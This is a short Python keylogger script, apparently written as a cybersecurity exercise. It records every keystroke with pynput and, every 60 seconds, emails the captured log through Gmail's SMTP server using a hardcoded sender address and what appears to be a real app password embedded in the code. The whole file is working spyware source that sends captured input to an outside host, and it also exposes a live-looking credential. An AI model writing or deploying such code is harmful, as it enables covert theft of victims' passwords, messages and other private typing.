from http import server

from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

EMAIL_ORIGEM = "testescibersec@gmail.com"
EMAIL_DESTINO = "testescibersec@gmail.com"
SENHA_EMAIL = "bbyybydjzagqpahw"

log = " "

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
    
        try:
            server = smtplib.SMTP_SSL("smtp.gmail.com", 587)
            server.set_debuglevel(1)
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar", e)

        log = ""

    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.tab:
            log += "\t"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        else:
            pass 

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()